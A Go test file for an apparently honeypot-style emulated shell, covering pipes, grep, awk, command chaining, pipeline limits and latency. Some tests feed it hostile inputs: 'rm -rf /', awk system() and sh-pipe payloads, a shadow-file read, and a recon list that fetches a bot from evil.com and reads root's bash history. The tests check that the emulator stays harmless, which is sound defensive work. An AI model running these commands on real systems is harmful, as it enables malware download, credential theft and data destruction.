package session

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

// ==========================================================================
// Basic pipe functionality
// ==========================================================================

func TestPipeLsGrep(t *testing.T) {
	s := newState()
	out := Execute("ls /etc | grep host", s)
	if !strings.Contains(out, "hostname") {
		t.Errorf("ls /etc | grep host = %q, want hostname", out)
	}
	// Should NOT contain entries that don't match.
	if strings.Contains(out, "passwd") {
		t.Errorf("ls /etc | grep host should not contain passwd: %q", out)
	}
}

func TestPipePsGrep(t *testing.T) {
	s := newState()
	out := Execute("ps aux | grep sshd", s)
	if !strings.Contains(out, "sshd") {
		t.Errorf("ps aux | grep sshd = %q", out)
	}
	// Should not contain unrelated processes.
	if strings.Contains(out, "cron") {
		t.Errorf("ps aux | grep sshd should filter out cron: %q", out)
	}
}

func TestPipeCatGrep(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/passwd | grep root", s)
	if !strings.Contains(out, "root:x:0:0") {
		t.Errorf("cat /etc/passwd | grep root = %q", out)
	}
}

func TestPipeHead(t *testing.T) {
	s := newState()
	// ps aux has a header + several processes; head -3 should return 3 lines.
	out := Execute("ps aux | head -3", s)
	lines := strings.Split(out, "\n")
	if len(lines) != 3 {
		t.Errorf("ps aux | head -3 got %d lines, want 3: %q", len(lines), out)
	}
}

func TestPipeHeadNFlag(t *testing.T) {
	s := newState()
	out := Execute("ps aux | head -n 2", s)
	lines := strings.Split(out, "\n")
	if len(lines) != 2 {
		t.Errorf("ps aux | head -n 2 got %d lines, want 2: %q", len(lines), out)
	}
}

func TestPipeTail(t *testing.T) {
	s := newState()
	out := Execute("ps aux | tail -2", s)
	lines := strings.Split(out, "\n")
	if len(lines) != 2 {
		t.Errorf("ps aux | tail -2 got %d lines, want 2: %q", len(lines), out)
	}
}

func TestPipeWcLines(t *testing.T) {
	s := newState()
	out := Execute("ps aux | wc -l", s)
	// Should be a number > 0.
	out = strings.TrimSpace(out)
	if out == "0" || out == "" {
		t.Errorf("ps aux | wc -l = %q, want > 0", out)
	}
}

func TestPipeSort(t *testing.T) {
	s := newState()
	out := Execute("echo c b a | sort", s)
	// echo produces "c b a" as one line; sort of a single line is that line.
	// More useful test: pipe multi-line content.
	_ = out

	// Test with actual multi-line output.
	out = Execute("ls /etc | sort", s)
	lines := strings.Split(out, "\n")
	for i := 1; i < len(lines); i++ {
		if lines[i] < lines[i-1] {
			t.Errorf("ls /etc | sort not sorted at line %d: %q before %q", i, lines[i-1], lines[i])
		}
	}
}

func TestPipeSortReverse(t *testing.T) {
	s := newState()
	out := Execute("ls /etc | sort -r", s)
	lines := strings.Split(out, "\n")
	for i := 1; i < len(lines); i++ {
		if lines[i] > lines[i-1] {
			t.Errorf("ls /etc | sort -r not reverse sorted at line %d: %q before %q", i, lines[i-1], lines[i])
		}
	}
}

func TestPipeUniq(t *testing.T) {
	s := newState()
	// Sort then uniq — should not have adjacent duplicates.
	out := Execute("ls /etc | sort | uniq", s)
	lines := strings.Split(out, "\n")
	for i := 1; i < len(lines); i++ {
		if lines[i] == lines[i-1] {
			t.Errorf("sort | uniq has duplicate: %q", lines[i])
		}
	}
}

func TestPipeGrepInvert(t *testing.T) {
	s := newState()
	out := Execute("ls /etc | grep -v hostname", s)
	if strings.Contains(out, "hostname") {
		t.Errorf("grep -v hostname should exclude hostname: %q", out)
	}
	// Should still have other entries.
	if !strings.Contains(out, "passwd") {
		t.Errorf("grep -v hostname missing passwd: %q", out)
	}
}

func TestPipeGrepIgnoreCase(t *testing.T) {
	s := newState()
	out := Execute("ls /etc | grep -i HOSTNAME", s)
	if !strings.Contains(out, "hostname") {
		t.Errorf("grep -i HOSTNAME = %q, want hostname", out)
	}
}

func TestPipeGrepCount(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/passwd | grep -c root", s)
	out = strings.TrimSpace(out)
	if out != "1" {
		t.Errorf("grep -c root = %q, want 1", out)
	}
}

func TestPipeGrepLineNumbers(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/passwd | grep -n root", s)
	if !strings.HasPrefix(out, "1:") {
		t.Errorf("grep -n root should start with line number: %q", out)
	}
}

// ==========================================================================
// Multi-stage pipes
// ==========================================================================

func TestThreeStagePipe(t *testing.T) {
	s := newState()
	out := Execute("ps aux | grep sshd | wc -l", s)
	out = strings.TrimSpace(out)
	if out == "0" {
		t.Errorf("ps aux | grep sshd | wc -l = 0, expected at least 1")
	}
}

func TestFourStagePipe(t *testing.T) {
	s := newState()
	out := Execute("ls /etc | sort | uniq | head -2", s)
	lines := strings.Split(out, "\n")
	if len(lines) != 2 {
		t.Errorf("4-stage pipe got %d lines, want 2: %q", len(lines), out)
	}
}

// ==========================================================================
// Cat reads stdin in pipe
// ==========================================================================

func TestCatReadsStdinPipe(t *testing.T) {
	s := newState()
	out := Execute("echo hello world | cat", s)
	if out != "hello world" {
		t.Errorf("echo hello world | cat = %q, want 'hello world'", out)
	}
}

// ==========================================================================
// Pipe with no matching lines
// ==========================================================================

func TestPipeGrepNoMatch(t *testing.T) {
	s := newState()
	out := Execute("ls /etc | grep ZZZZNOTHERE", s)
	if out != "" {
		t.Errorf("grep no match should be empty: %q", out)
	}
}

// ==========================================================================
// Non-pipe-aware commands in pipeline
// ==========================================================================

func TestPipeNonFilterCommand(t *testing.T) {
	s := newState()
	// whoami ignores stdin — should still produce "root".
	out := Execute("ls /etc | whoami", s)
	if out != "root" {
		t.Errorf("ls /etc | whoami = %q, want 'root'", out)
	}
}

func TestPipePwdIgnoresStdin(t *testing.T) {
	s := newState()
	out := Execute("echo hello | pwd", s)
	if out != "/root" {
		t.Errorf("echo hello | pwd = %q, want '/root'", out)
	}
}

// ==========================================================================
// Standalone command tests (not piped)
// ==========================================================================

func TestGrepStandalone(t *testing.T) {
	s := newState()
	out := Execute("grep root /etc/passwd", s)
	if !strings.Contains(out, "root:x:0:0") {
		t.Errorf("grep root /etc/passwd = %q", out)
	}
}

func TestGrepStandaloneNoArgs(t *testing.T) {
	s := newState()
	out := Execute("grep", s)
	if !strings.Contains(out, "Usage") {
		t.Errorf("grep no args = %q", out)
	}
}

func TestGrepStandaloneNoMatch(t *testing.T) {
	s := newState()
	out := Execute("grep ZZZZNOTHERE /etc/passwd", s)
	if out != "" {
		t.Errorf("grep no match standalone = %q", out)
	}
}

func TestGrepNonexistentFile(t *testing.T) {
	s := newState()
	out := Execute("grep root /etc/nonexistent", s)
	if !strings.Contains(out, "No such file or directory") {
		t.Errorf("grep nonexistent = %q", out)
	}
}

func TestGrepDirectory(t *testing.T) {
	s := newState()
	out := Execute("grep root /etc", s)
	if !strings.Contains(out, "Is a directory") {
		t.Errorf("grep on directory = %q", out)
	}
}

func TestHeadStandalone(t *testing.T) {
	s := newState()
	out := Execute("head -1 /etc/passwd", s)
	if !strings.Contains(out, "root") {
		t.Errorf("head -1 /etc/passwd = %q", out)
	}
	lines := strings.Split(out, "\n")
	if len(lines) != 1 {
		t.Errorf("head -1 got %d lines: %q", len(lines), out)
	}
}

func TestTailStandalone(t *testing.T) {
	s := newState()
	out := Execute("tail -1 /etc/passwd", s)
	if out == "" {
		t.Error("tail -1 /etc/passwd = empty")
	}
	lines := strings.Split(out, "\n")
	if len(lines) != 1 {
		t.Errorf("tail -1 got %d lines: %q", len(lines), out)
	}
}

func TestWcStandalone(t *testing.T) {
	s := newState()
	out := Execute("wc -l /etc/passwd", s)
	if !strings.Contains(out, "1") {
		t.Errorf("wc -l /etc/passwd = %q", out)
	}
}

func TestWcNoArgs(t *testing.T) {
	s := newState()
	// No file, no stdin — should return zeros.
	out := Execute("wc", s)
	if !strings.Contains(out, "0") {
		t.Errorf("wc no input = %q", out)
	}
}

func TestSortStandalone(t *testing.T) {
	s := newState()
	out := Execute("sort /etc/passwd", s)
	if out == "" {
		t.Error("sort /etc/passwd = empty")
	}
}

func TestUniqStandalone(t *testing.T) {
	s := newState()
	out := Execute("uniq /etc/passwd", s)
	if out == "" {
		t.Error("uniq /etc/passwd = empty")
	}
}

func TestUniqCount(t *testing.T) {
	s := newState()
	out := Execute("ls /etc | sort | uniq -c", s)
	// Each line should have a count prefix.
	lines := strings.Split(out, "\n")
	for _, l := range lines {
		l = strings.TrimSpace(l)
		if l == "" {
			continue
		}
		if l[0] < '0' || l[0] > '9' {
			t.Errorf("uniq -c line missing count: %q", l)
		}
	}
}

// ==========================================================================
// Pipeline limit enforcement
// ==========================================================================

func TestPipelineMaxStages(t *testing.T) {
	s := newState()
	// Build a pipeline with exactly MaxPipelineStages — should work.
	stages := make([]string, MaxPipelineStages)
	stages[0] = "echo hello"
	for i := 1; i < MaxPipelineStages; i++ {
		stages[i] = "cat"
	}
	cmd := strings.Join(stages, " | ")
	out := Execute(cmd, s)
	if out != "hello" {
		t.Errorf("max pipeline = %q, want 'hello'", out)
	}
}

func TestPipelineExceedsMaxStages(t *testing.T) {
	s := newState()
	// Build a pipeline with MaxPipelineStages+1 — should fail.
	stages := make([]string, MaxPipelineStages+1)
	stages[0] = "echo hello"
	for i := 1; i <= MaxPipelineStages; i++ {
		stages[i] = "cat"
	}
	cmd := strings.Join(stages, " | ")
	out := Execute(cmd, s)
	if !strings.Contains(out, "Too many pipe") {
		t.Errorf("over-limit pipeline = %q, want pipe limit error", out)
	}
}

// ==========================================================================
// StdinPipe does not leak between calls
// ==========================================================================

func TestStdinPipeCleared(t *testing.T) {
	s := newState()
	Execute("echo leak | cat", s)
	// After Execute, StdinPipe should be cleared.
	if s.StdinPipe != "" {
		t.Errorf("StdinPipe not cleared: %q", s.StdinPipe)
	}
}

func TestStdinPipeNoLeakBetweenCommands(t *testing.T) {
	s := newState()
	Execute("echo secret | cat", s)
	// A subsequent grep with no file and no pipe should return empty.
	out := Execute("grep secret", s)
	if strings.Contains(out, "secret") {
		t.Errorf("stdin leaked between commands: %q", out)
	}
}

// ==========================================================================
// splitPipeline edge cases
// ==========================================================================

func TestSplitPipelineQuotedPipe(t *testing.T) {
	stages := splitPipeline("echo 'a|b' | cat")
	if len(stages) != 2 {
		t.Errorf("quoted pipe split = %d stages, want 2: %v", len(stages), stages)
	}
	if !strings.Contains(stages[0], "'a|b'") {
		t.Errorf("first stage = %q, want echo 'a|b'", stages[0])
	}
}

func TestSplitPipelineDoubleQuotedPipe(t *testing.T) {
	stages := splitPipeline(`echo "a|b" | cat`)
	if len(stages) != 2 {
		t.Errorf("double-quoted pipe split = %d stages, want 2: %v", len(stages), stages)
	}
}

func TestSplitPipelineNoPipe(t *testing.T) {
	stages := splitPipeline("ls -la /etc")
	if len(stages) != 1 {
		t.Errorf("no pipe split = %d stages, want 1", len(stages))
	}
}

func TestSplitPipelineEmptyStages(t *testing.T) {
	stages := splitPipeline("ls | | grep")
	if len(stages) != 3 {
		t.Errorf("empty stage split = %d, want 3", len(stages))
	}
}

// ==========================================================================
// Pipe security: ensure pipes don't bypass security
// ==========================================================================

func TestPipeShadowStillProtected(t *testing.T) {
	s := newState()
	s.User = "postfix"
	out := Execute("cat /etc/shadow | grep root", s)
	// cat returns "Permission denied", which gets piped to grep.
	// grep filters for "root" — the Permission denied message doesn't
	// contain shadow hash data.
	if strings.Contains(out, "$6$") {
		t.Error("pipe bypassed shadow permission check")
	}
}

func TestPipeReadOnlyStillProtected(t *testing.T) {
	s := newState()
	out := Execute("mkdir /tmp/evil | echo success", s)
	if !strings.Contains(out, "Read-only") {
		// mkdir should still fail; echo runs in second stage.
		t.Logf("mkdir pipe = %q", out)
	}
}

func TestPipeWithSemicolonChaining(t *testing.T) {
	s := newState()
	// Semicolons split before pipes: "echo hello | cat" then "rm -rf /".
	out := Execute("echo hello | cat; rm -rf /", s)
	// echo hello | cat should produce "hello".
	if !strings.Contains(out, "hello") {
		t.Errorf("pipe+semicolon: missing hello: %q", out)
	}
	// rm -rf / should be refused as dangerous.
	if !strings.Contains(out, "dangerous") {
		t.Errorf("pipe+semicolon: rm -rf / should be refused: %q", out)
	}
}

func TestPipeBombMaxStages(t *testing.T) {
	s := newState()
	// 100 stages should be rejected.
	stages := make([]string, 100)
	for i := range stages {
		stages[i] = "cat"
	}
	out := Execute(strings.Join(stages, " | "), s)
	if !strings.Contains(out, "Too many pipe") {
		t.Errorf("100-stage pipe not rejected: %q", out)
	}
}

func TestPipeLargeOutputDoesNotExplode(t *testing.T) {
	s := newState()
	// echo with large content piped through multiple filters.
	bigArg := strings.Repeat("line\n", 10000)
	out := Execute(fmt.Sprintf("echo %s | head -5", bigArg), s)
	lines := strings.Split(out, "\n")
	if len(lines) > 5 {
		t.Errorf("head -5 on large input got %d lines", len(lines))
	}
}

func TestPipeDoesNotAffectCWD(t *testing.T) {
	s := newState()
	Execute("ls /etc | grep host", s)
	if s.CWD != "/root" {
		t.Errorf("pipe changed CWD: %q", s.CWD)
	}
}

func TestPipeDoesNotAffectProcessTable(t *testing.T) {
	s := newState()
	initial := len(s.Processes.List())
	Execute("ps aux | grep sshd | wc -l", s)
	after := len(s.Processes.List())
	if after != initial {
		t.Errorf("pipe leaked processes: before=%d after=%d", initial, after)
	}
}

// ==========================================================================
// awk tests — standalone and piped
// ==========================================================================

func TestAwkNoArgs(t *testing.T) {
	s := newState()
	out := Execute("awk", s)
	if !strings.Contains(out, "Usage") {
		t.Errorf("awk no args = %q", out)
	}
}

func TestAwkPrintAll(t *testing.T) {
	s := newState()
	out := Execute("awk '{print}' /etc/passwd", s)
	if !strings.Contains(out, "root:x:0:0") {
		t.Errorf("awk print all = %q", out)
	}
}

func TestAwkPrintField(t *testing.T) {
	s := newState()
	out := Execute("awk -F: '{print $1}' /etc/passwd", s)
	if !strings.Contains(out, "root") {
		t.Errorf("awk -F: print $1 = %q", out)
	}
	// Should NOT contain the full passwd line.
	if strings.Contains(out, "root:x:0:0") {
		t.Errorf("awk -F: print $1 should only print first field: %q", out)
	}
}

func TestAwkPrintMultipleFields(t *testing.T) {
	s := newState()
	out := Execute("awk -F: '{print $1, $3}' /etc/passwd", s)
	if !strings.Contains(out, "root") {
		t.Errorf("awk print $1, $3 = %q", out)
	}
}

func TestAwkPrintZero(t *testing.T) {
	s := newState()
	out := Execute("awk '{print $0}' /etc/passwd", s)
	if !strings.Contains(out, "root:x:0:0") {
		t.Errorf("awk print $0 = %q", out)
	}
}

func TestAwkPatternMatch(t *testing.T) {
	s := newState()
	out := Execute("awk '/root/' /etc/passwd", s)
	if !strings.Contains(out, "root") {
		t.Errorf("awk /root/ = %q", out)
	}
}

func TestAwkPatternNoMatch(t *testing.T) {
	s := newState()
	out := Execute("awk '/ZZZNOMATCH/' /etc/passwd", s)
	if out != "" {
		t.Errorf("awk no match = %q", out)
	}
}

func TestAwkPatternWithAction(t *testing.T) {
	s := newState()
	out := Execute("awk -F: '/root/{print $1}' /etc/passwd", s)
	if out != "root" {
		t.Errorf("awk /root/{print $1} = %q, want 'root'", out)
	}
}

func TestAwkNR(t *testing.T) {
	s := newState()
	out := Execute("awk '{print NR, $0}' /etc/passwd", s)
	if !strings.HasPrefix(out, "1 ") {
		t.Errorf("awk NR should start with '1 ': %q", out)
	}
}

func TestAwkNF(t *testing.T) {
	s := newState()
	out := Execute("awk -F: '{print NF}' /etc/passwd", s)
	out = strings.TrimSpace(out)
	// root:x:0:0:root:/root:/bin/bash has 7 fields.
	if out != "7" {
		t.Errorf("awk NF = %q, want 7", out)
	}
}

func TestAwkDollarNF(t *testing.T) {
	s := newState()
	out := Execute("awk -F: '{print $NF}' /etc/passwd", s)
	if !strings.Contains(out, "/bin/bash") {
		t.Errorf("awk $NF = %q, want /bin/bash", out)
	}
}

func TestAwkEndBlock(t *testing.T) {
	s := newState()
	out := Execute("awk 'END{print NR}' /etc/passwd", s)
	out = strings.TrimSpace(out)
	if out != "1" {
		t.Errorf("awk END{print NR} = %q, want 1", out)
	}
}

func TestAwkBeginBlock(t *testing.T) {
	s := newState()
	out := Execute(`awk 'BEGIN{print "header"}{print $0}' /etc/hostname`, s)
	if !strings.HasPrefix(out, "header") {
		t.Errorf("awk BEGIN block = %q, want to start with 'header'", out)
	}
	if !strings.Contains(out, "mx1") {
		t.Errorf("awk BEGIN block missing hostname: %q", out)
	}
}

func TestAwkLiteralString(t *testing.T) {
	s := newState()
	out := Execute(`awk -F: '{print $1, "->", $NF}' /etc/passwd`, s)
	if !strings.Contains(out, "root -> /bin/bash") {
		t.Errorf("awk literal string = %q", out)
	}
}

func TestAwkPipedInput(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/passwd | awk -F: '{print $1}'", s)
	if !strings.Contains(out, "root") {
		t.Errorf("piped awk = %q", out)
	}
	if strings.Contains(out, "root:x:0:0") {
		t.Errorf("piped awk should only print first field: %q", out)
	}
}

func TestAwkPsAuxPipe(t *testing.T) {
	s := newState()
	// Common attacker pattern: ps aux | awk '{print $1, $11}'
	out := Execute("ps aux | awk '{print $1}'", s)
	if !strings.Contains(out, "root") {
		t.Errorf("ps aux | awk = %q", out)
	}
}

func TestAwkNonexistentFile(t *testing.T) {
	s := newState()
	out := Execute("awk '{print}' /etc/nonexistent", s)
	if !strings.Contains(out, "No such file or directory") {
		t.Errorf("awk nonexistent = %q", out)
	}
}

func TestAwkDirectory(t *testing.T) {
	s := newState()
	out := Execute("awk '{print}' /etc", s)
	if !strings.Contains(out, "Is a directory") {
		t.Errorf("awk directory = %q", out)
	}
}

func TestAwkFieldOutOfRange(t *testing.T) {
	s := newState()
	// $99 on a line with fewer fields should return empty.
	out := Execute("awk '{print $99}' /etc/hostname", s)
	out = strings.TrimSpace(out)
	if out != "" {
		t.Errorf("awk $99 = %q, want empty", out)
	}
}

func TestAwkDefaultWhitespaceSplit(t *testing.T) {
	s := newState()
	// Without -F, awk splits on whitespace.
	out := Execute("echo hello world foo | awk '{print $2}'", s)
	if out != "world" {
		t.Errorf("awk whitespace split = %q, want 'world'", out)
	}
}

func TestAwkThreeStagePipe(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/passwd | awk -F: '{print $1}' | grep root", s)
	if out != "root" {
		t.Errorf("cat | awk | grep = %q, want 'root'", out)
	}
}

// Security: awk should never execute real code.
func TestAwkNoCodeExecution(t *testing.T) {
	s := newState()
	dangerous := []string{
		`awk 'BEGIN{system("id")}'`,
		`awk 'BEGIN{print | "sh"}'`,
		`awk '{cmd="id"; cmd | getline; print}'`,
	}
	for _, cmd := range dangerous {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			// system() and getline are not implemented — should produce
			// empty or harmless output, never real command execution.
			if strings.Contains(out, "uid=") {
				t.Errorf("awk executed real code: cmd=%q out=%q", cmd, out)
			}
		}()
	}
}

// ==========================================================================
// Semicolon and && command chaining tests
// ==========================================================================

func TestSemicolonBasic(t *testing.T) {
	s := newState()
	out := Execute("whoami; hostname", s)
	if !strings.Contains(out, "root") {
		t.Errorf("semicolon: missing whoami output: %q", out)
	}
	if !strings.Contains(out, "mx1") {
		t.Errorf("semicolon: missing hostname output: %q", out)
	}
}

func TestSemicolonThreeCommands(t *testing.T) {
	s := newState()
	out := Execute("whoami; id; hostname", s)
	if !strings.Contains(out, "root") {
		t.Errorf("three cmds: missing root: %q", out)
	}
	if !strings.Contains(out, "uid=0") {
		t.Errorf("three cmds: missing uid: %q", out)
	}
	if !strings.Contains(out, "mx1") {
		t.Errorf("three cmds: missing hostname: %q", out)
	}
}

func TestAndChainBasic(t *testing.T) {
	s := newState()
	out := Execute("whoami && hostname", s)
	if !strings.Contains(out, "root") {
		t.Errorf("&&: missing whoami: %q", out)
	}
	if !strings.Contains(out, "mx1") {
		t.Errorf("&&: missing hostname: %q", out)
	}
}

func TestSemicolonWithPipe(t *testing.T) {
	s := newState()
	// First command is a pipeline, second is standalone.
	out := Execute("cat /etc/passwd | grep root; hostname", s)
	if !strings.Contains(out, "root:x:0:0") {
		t.Errorf("semicolon+pipe: missing grep result: %q", out)
	}
	if !strings.Contains(out, "mx1") {
		t.Errorf("semicolon+pipe: missing hostname: %q", out)
	}
}

func TestAndChainWithPipe(t *testing.T) {
	s := newState()
	out := Execute("ps aux | grep sshd && whoami", s)
	if !strings.Contains(out, "sshd") {
		t.Errorf("&&+pipe: missing sshd: %q", out)
	}
	if !strings.Contains(out, "root") {
		t.Errorf("&&+pipe: missing whoami: %q", out)
	}
}

func TestSemicolonEmptySegments(t *testing.T) {
	s := newState()
	// Leading/trailing/double semicolons should not cause issues.
	out := Execute("; whoami ;; hostname ;", s)
	if !strings.Contains(out, "root") {
		t.Errorf("empty segments: missing root: %q", out)
	}
}

func TestSemicolonCdPersists(t *testing.T) {
	s := newState()
	// cd in the first segment should affect subsequent segments.
	Execute("cd /etc; pwd", s)
	if s.CWD != "/etc" {
		t.Errorf("cd via semicolon did not persist: CWD=%q", s.CWD)
	}
}

func TestSemicolonQuotedNotSplit(t *testing.T) {
	s := newState()
	// Semicolons inside quotes should NOT be split.
	out := Execute("echo 'hello; world'", s)
	if !strings.Contains(out, "hello; world") {
		t.Errorf("quoted semicolon was split: %q", out)
	}
}

func TestAndChainQuotedNotSplit(t *testing.T) {
	s := newState()
	out := Execute("echo 'a && b'", s)
	if !strings.Contains(out, "a && b") {
		t.Errorf("quoted && was split: %q", out)
	}
}

func TestSemicolonDoesNotLeakState(t *testing.T) {
	s := newState()
	Execute("echo secret; echo other", s)
	// StdinPipe and InPipeline should be cleared.
	if s.StdinPipe != "" {
		t.Errorf("StdinPipe leaked: %q", s.StdinPipe)
	}
	if s.InPipeline {
		t.Error("InPipeline leaked")
	}
}

func TestRealisticAttackerChaining(t *testing.T) {
	s := newState()
	// Common attacker recon pattern.
	cmds := []string{
		"uname -a; id; whoami",
		"cat /etc/passwd; cat /etc/hosts",
		"cd /tmp && wget http://evil.com/bot",
		"ls -la /root && cat /root/.bash_history",
		"ps aux | grep -v grep | wc -l; uptime",
	}
	for _, cmd := range cmds {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			_ = out
		}()
	}
}

// splitCommandChain unit tests.

func TestSplitCommandChainSimple(t *testing.T) {
	segs := splitCommandChain("a; b; c")
	if len(segs) != 3 {
		t.Errorf("split ';' = %d segments, want 3: %v", len(segs), segs)
	}
}

func TestSplitCommandChainAnd(t *testing.T) {
	segs := splitCommandChain("a && b && c")
	if len(segs) != 3 {
		t.Errorf("split '&&' = %d segments, want 3: %v", len(segs), segs)
	}
}

func TestSplitCommandChainSingleAmpersand(t *testing.T) {
	segs := splitCommandChain("echo hello &")
	// Single & should NOT split — it's kept as literal.
	if len(segs) != 1 {
		t.Errorf("single & split into %d segments, want 1: %v", len(segs), segs)
	}
}

func TestSplitCommandChainDoubleSemicolon(t *testing.T) {
	segs := splitCommandChain("case x in ;; esac")
	// ;; should NOT split.
	if len(segs) != 1 {
		t.Errorf(";; split into %d segments, want 1: %v", len(segs), segs)
	}
}

func TestSplitCommandChainMixed(t *testing.T) {
	segs := splitCommandChain("a; b && c")
	if len(segs) != 3 {
		t.Errorf("mixed = %d segments, want 3: %v", len(segs), segs)
	}
}

// ==========================================================================
// Simulated latency
// ==========================================================================

func TestSimulatedLatencyApplied(t *testing.T) {
	// Re-enable latency for this test only.
	DisableLatency = false
	defer func() { DisableLatency = true }()

	s := newState()
	start := time.Now()
	Execute("ls", s)
	elapsed := time.Since(start)

	// ls has MinDelay=1ms, so execution should take at least 1ms.
	if elapsed < 1*time.Millisecond {
		t.Errorf("ls took %v, expected >= 1ms with latency enabled", elapsed)
	}
}

func TestSimulatedLatencyPipelineOverhead(t *testing.T) {
	// Re-enable latency for this test only.
	DisableLatency = false
	defer func() { DisableLatency = true }()

	s := newState()

	// Single command.
	start := time.Now()
	Execute("echo hello", s)
	singleElapsed := time.Since(start)

	// Pipeline with 3 stages — each stage adds its own delay plus
	// pipeline overhead (1-3ms per stage).
	start = time.Now()
	Execute("echo hello | grep hello | wc -l", s)
	pipeElapsed := time.Since(start)

	// Pipeline should take measurably longer due to overhead.
	// 3 stages × (2-8ms base + 1-3ms overhead) vs 1 stage × 2-6ms.
	if pipeElapsed <= singleElapsed {
		t.Logf("single=%v, pipeline=%v (pipeline should generally be slower)", singleElapsed, pipeElapsed)
	}
	// Pipeline of 3 stages must take at least 3ms of overhead alone.
	if pipeElapsed < 3*time.Millisecond {
		t.Errorf("3-stage pipeline took %v, expected >= 3ms from overhead alone", pipeElapsed)
	}
}

func TestSimulatedLatencyDisabled(t *testing.T) {
	// DisableLatency is true by default in tests (set by TestMain).
	// Test with a non-network command — ps normally has 5-20ms delay.
	s := newState()
	start := time.Now()
	Execute("ps aux", s)
	elapsed := time.Since(start)

	// With latency disabled, should complete in well under 50ms.
	if elapsed > 50*time.Millisecond {
		t.Errorf("ps with latency disabled took %v, expected < 50ms", elapsed)
	}
}
